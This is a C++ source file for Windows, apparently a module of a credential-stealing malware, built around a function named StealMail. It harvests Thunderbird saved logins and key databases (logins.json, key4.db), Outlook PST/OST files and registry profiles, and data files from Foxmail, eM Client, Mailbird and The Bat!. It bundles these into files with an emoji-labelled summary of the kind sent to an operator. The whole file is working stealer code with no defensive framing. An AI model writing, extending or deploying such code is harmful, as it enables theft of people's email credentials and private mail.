#include "mail.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <map>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 8 * 1024 * 1024;
static const uint64_t kMaxTotal = 32 * 1024 * 1024;
static const int kMaxFiles = 64;

static std::string MEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string MLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string MTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}
static std::string MClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    if (o.size() > 160) o.resize(160);
    return o;
}
static bool MHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool MIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string MSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}

struct MCtx {
    MailOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};

static void MAccount(MCtx& c, const std::string& a) {
    std::string t = MClean(a);
    if (t.empty() || t.size() > 120) return;
    auto& v = c.o->accounts;
    if (std::find(v.begin(), v.end(), t) == v.end() && v.size() < 32) {
        v.push_back(t);
        c.o->naccounts = (long)v.size();
    }
}

static void MAddBuf(MCtx& c, const std::string& rel, const uint8_t* d, size_t n) {
    if (n == 0 || n > kMaxFile) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    MailFile f;
    f.rel = rel;
    f.data.assign(d, d + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
}

static void MAddFile(MCtx& c, const std::string& full, const std::string& rel) {
    if (full.empty() || !MHasFile(full)) return;
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxFile) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string b((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (b.empty()) return;
    MAddBuf(c, rel, (const uint8_t*)b.data(), b.size());
}

// prefs.js: mail.server.server<N>.hostname + .userName -> "user@host"
static void MParsePrefs(MCtx& c, const std::string& prefsPath) {
    std::ifstream f(prefsPath, std::ios::binary);
    if (!f) return;
    std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (s.empty()) return;
    if (s.size() > 1024 * 1024) s.resize(1024 * 1024);
    // mapa serverId -> host/user
    std::map<std::string, std::string> hosts, users;
    size_t i = 0;
    while (i < s.size()) {
        size_t j = s.find('\n', i);
        std::string ln = (j == std::string::npos) ? s.substr(i) : s.substr(i, j - i);
        i = (j == std::string::npos) ? s.size() : j + 1;
        std::string low = MLower(ln);
        const char* hk = "mail.server.server";
        size_t p = low.find(hk);
        if (p == std::string::npos) continue;
        size_t dot = low.find('.', p + strlen(hk) + 1);
        if (dot == std::string::npos) continue;
        // id entre "server" y siguiente '.'
        size_t idStart = p + strlen(hk) + 1;
        std::string id = low.substr(idStart, dot - idStart);
        // valor entre comillas
        size_t q1 = ln.find('"', dot);
        if (q1 == std::string::npos) continue;
        size_t q2 = ln.find('"', q1 + 1);
        if (q2 == std::string::npos || q2 - q1 > 256) continue;
        // nombre del campo
        size_t qp = ln.rfind('"', q1 - 1);
        std::string field;
        if (qp != std::string::npos) {
            size_t qp2 = ln.find('"', qp + 1);
            // campo es el prefijo: user_pref("mail.server.server2.hostname", ...)
            // extraemos entre ultimo '.' y '",'
            size_t ld = ln.rfind('.', q1);
            if (ld != std::string::npos && ld > dot) field = MLower(ln.substr(ld + 1, q1 - ld - 2));
        }
        std::string val = ln.substr(q1 + 1, q2 - q1 - 1);
        if (field == "hostname") hosts[id] = val;
        else if (field == "username") users[id] = val;
    }
    for (auto& kv : hosts) {
        std::string u = users.count(kv.first) ? users[kv.first] : "";
        std::string acc = u.empty() ? kv.second : (u + "@" + kv.second);
        MAccount(c, "Thunderbird: " + acc);
    }
}

// Vuelca valores de una clave de registro a texto (para perfiles Outlook)
static void MDumpReg(HKEY root, const wchar_t* sub, std::string& out, int maxSubs) {
    HKEY h = nullptr;
    if (RegOpenKeyExW(root, sub, 0, KEY_READ, &h) != ERROR_SUCCESS) return;
    wchar_t sn[256];
    int n = 0;
    for (DWORD i = 0;; i++) {
        DWORD nn = 256;
        if (RegEnumKeyExW(h, i, sn, &nn, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) break;
        if (n >= maxSubs) break;
        std::string name = WideToUtf8(std::wstring(sn, nn));
        out += "[" + name + "]\n";
        HKEY hs = nullptr;
        if (RegOpenKeyExW(h, sn, 0, KEY_READ, &hs) == ERROR_SUCCESS) {
            // solo cuenta valores, no vuelca binarios gigantes
            DWORD nv = 0;
            if (RegQueryInfoKeyW(hs, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr,
                                 &nv, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS)
                out += "  values=" + std::to_string(nv) + "\n";
            RegCloseKey(hs);
        }
        n++;
    }
    RegCloseKey(h);
}

MailOut StealMail() {
    MailOut o;
    MCtx c;
    c.o = &o;
    try {
        std::string appdata = MEnv(L"APPDATA");
        std::string local = MEnv(L"LOCALAPPDATA");
        std::string home = MEnv(L"USERPROFILE");

        // ---- Outlook: inventario PST/OST + perfiles de registro ----
        {
            std::string inv;
            if (!local.empty()) {
                std::string od = local + "\\Microsoft\\Outlook";
                if (MIsDir(od)) {
                    std::error_code ec;
                    fs::directory_iterator it(od, ec);
                    int n = 0;
                    if (!ec) for (auto& e : it) {
                        if (n >= 32) break;
                        std::error_code ec2;
                        if (!e.is_regular_file(ec2) || ec2) continue;
                        std::string fn;
                        try { fn = e.path().filename().string(); } catch (...) { continue; }
                        std::string fl = MLower(fn);
                        std::error_code ec3;
                        auto sz = fs::file_size(e.path(), ec3);
                        uint64_t kb = ec3 ? 0 : (uint64_t)sz / 1024;
                        inv += fn + " (" + std::to_string(kb) + " KB)\n";
                        // copia solo ficheros pequenos (xml/srs/dat); pst/ost solo si <=8MB
                        bool small = !ec3 && sz > 0 && sz <= kMaxFile;
                        bool isCfg = fl.size() >= 4 && (fl.compare(fl.size()-4,4,".xml")==0 ||
                                     fl.compare(fl.size()-4,4,".srs")==0 || fl.compare(fl.size()-4,4,".dat")==0);
                        if (isCfg && small) MAddFile(c, e.path().string(), "Mail/Outlook/" + MSafe(fn));
                        else if ((fl.size()>=4 && fl.compare(fl.size()-4,4,".pst")==0) ||
                                 (fl.size()>=4 && fl.compare(fl.size()-4,4,".ost")==0)) {
                            if (small) MAddFile(c, e.path().string(), "Mail/Outlook/" + MSafe(fn));
                            else MAccount(c, "Outlook: " + fn + " (" + std::to_string(kb/1024) + " MB, inventoried)");
                        }
                        n++;
                    }
                }
            }
            std::string reg;
            MDumpReg(HKEY_CURRENT_USER, L"Software\\Microsoft\\Office\\16.0\\Outlook\\Profiles", reg, 32);
            MDumpReg(HKEY_CURRENT_USER, L"Software\\Microsoft\\Office\\15.0\\Outlook\\Profiles", reg, 32);
            MDumpReg(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles", reg, 32);
            std::string txt = inv.empty() ? "No Outlook files inventoried.\n" : ("Inventory:\n" + inv);
            if (!reg.empty()) txt += "\nProfiles:\n" + reg;
            if (!inv.empty() || !reg.empty()) {
                MAddBuf(c, "Mail/Outlook/Accounts.txt", (const uint8_t*)txt.data(), txt.size());
                if (!inv.empty()) MAccount(c, "Outlook: profile present (" + std::to_string(o.files.size()) + " files)");
            }
        }

        // ---- Thunderbird ----
        if (!appdata.empty()) {
            std::string tb = appdata + "\\Thunderbird";
            MAddFile(c, tb + "\\profiles.ini", "Mail/Thunderbird/profiles.ini");
            MAddFile(c, tb + "\\installs.ini", "Mail/Thunderbird/installs.ini");
            std::string profBase = tb + "\\Profiles";
            if (MIsDir(profBase)) {
                std::error_code ec;
                fs::directory_iterator it(profBase, ec);
                int nd = 0;
                if (!ec) for (auto& d : it) {
                    if (nd >= 8) break;
                    std::error_code ec2;
                    if (!d.is_directory(ec2) || ec2) continue;
                    std::string dn;
                    try { dn = d.path().filename().string(); } catch (...) { continue; }
                    std::string base = d.path().string();
                    MAddFile(c, base + "\\logins.json", "Mail/Thunderbird/" + MSafe(dn) + "_logins.json");
                    MAddFile(c, base + "\\key4.db", "Mail/Thunderbird/" + MSafe(dn) + "_key4.db");
                    MAddFile(c, base + "\\cert9.db", "Mail/Thunderbird/" + MSafe(dn) + "_cert9.db");
                    MAddFile(c, base + "\\prefs.js", "Mail/Thunderbird/" + MSafe(dn) + "_prefs.js");
                    std::string prefs = base + "\\prefs.js";
                    if (MHasFile(prefs)) MParsePrefs(c, prefs);
                    // inventario ImapMail/Mail (nombres de carpetas = cuentas)
                    for (const char* sub : {"ImapMail", "Mail"}) {
                        std::string sd = base + "\\" + sub;
                        if (!MIsDir(sd)) continue;
                        std::error_code ec4;
                        fs::directory_iterator jt(sd, ec4);
                        int m = 0;
                        if (!ec4) for (auto& e : jt) {
                            if (m >= 12) break;
                            std::error_code ec5;
                            bool isDir = false;
                            try { isDir = e.is_directory(ec5); } catch (...) { continue; }
                            if (ec5) continue;
                            std::string fn;
                            try { fn = e.path().filename().string(); } catch (...) { continue; }
                            if (isDir) MAccount(c, "Thunderbird: " + fn);
                            m++;
                        }
                    }
                    nd++;
                }
            }
        }

        // ---- Foxmail / eM Client / Mailbird / TheBat (best effort, solo pequenos) ----
        if (!appdata.empty()) {
            auto smallDir = [&](const std::string& dir, const std::string& zip, const char** exts, int ne) {
                if (!MIsDir(dir)) return;
                std::error_code ec;
                fs::directory_iterator it(dir, ec);
                int n = 0;
                if (ec) return;
                for (auto& e : it) {
                    if (n >= 12 || (int)o.files.size() >= kMaxFiles) break;
                    std::error_code ec2;
                    if (!e.is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = e.path().filename().string(); } catch (...) { continue; }
                    std::string fl = MLower(fn);
                    bool ok = (ne == 0);
                    for (int k = 0; k < ne && !ok; k++) {
                        size_t el = strlen(exts[k]);
                        if (fl.size() >= el && fl.compare(fl.size()-el, el, exts[k]) == 0) ok = true;
                    }
                    if (!ok) continue;
                    MAddFile(c, e.path().string(), zip + "/" + MSafe(fn));
                    n++;
                }
            };
            static const char* kDb[] = {".stg", ".ini", ".xml", ".dat", ".box", ".json", ".db"};
            smallDir(appdata + "\\Foxmail", "Mail/Foxmail", kDb, 7);
            smallDir(appdata + "\\eM Client", "Mail/eM-Client", kDb, 7);
            smallDir(appdata + "\\Mailbird", "Mail/Mailbird", kDb, 7);
            smallDir(appdata + "\\The Bat!", "Mail/TheBat", kDb, 7);
        }
        // Windows Mail (UWP) -> solo inventario de paquetes
        if (!local.empty()) {
            std::string pkgs = local + "\\Packages";
            if (MIsDir(pkgs)) {
                std::error_code ec;
                fs::directory_iterator it(pkgs, ec);
                if (!ec) for (auto& e : it) {
                    std::error_code ec2;
                    if (!e.is_directory(ec2) || ec2) continue;
                    std::string dn;
                    try { dn = e.path().filename().string(); } catch (...) { continue; }
                    std::string low = MLower(dn);
                    if (low.find("windowscommunicationsapps") != std::string::npos ||
                        low.find("windowsmail") != std::string::npos) {
                        MAccount(c, "WindowsMail: package present");
                        break;
                    }
                }
            }
        }
        (void)home;

        o.nfiles = (long)o.files.size();
        o.naccounts = (long)o.accounts.size();
    } catch (...) {}

    std::string r = "\xF0\x9F\x93\xA7 Mail \xF0\x9F\x93\xA7\n";
    if (!o.found && o.files.empty() && o.accounts.empty()) {
        r += "  \xE2\x80\xA2 No mail artefacts found";
    } else {
        r += "  \xE2\x80\xA2 accounts=" + std::to_string(o.naccounts) +
             " files=" + std::to_string(o.nfiles);
        size_t n = o.accounts.size() > 12 ? 12 : o.accounts.size();
        for (size_t i = 0; i < n; i++) r += "\n  \xE2\x80\xA2 " + MClean(o.accounts[i]);
        if (o.accounts.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(o.accounts.size() - n) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildMailMsg(const MailOut& m) { return m.summary; }
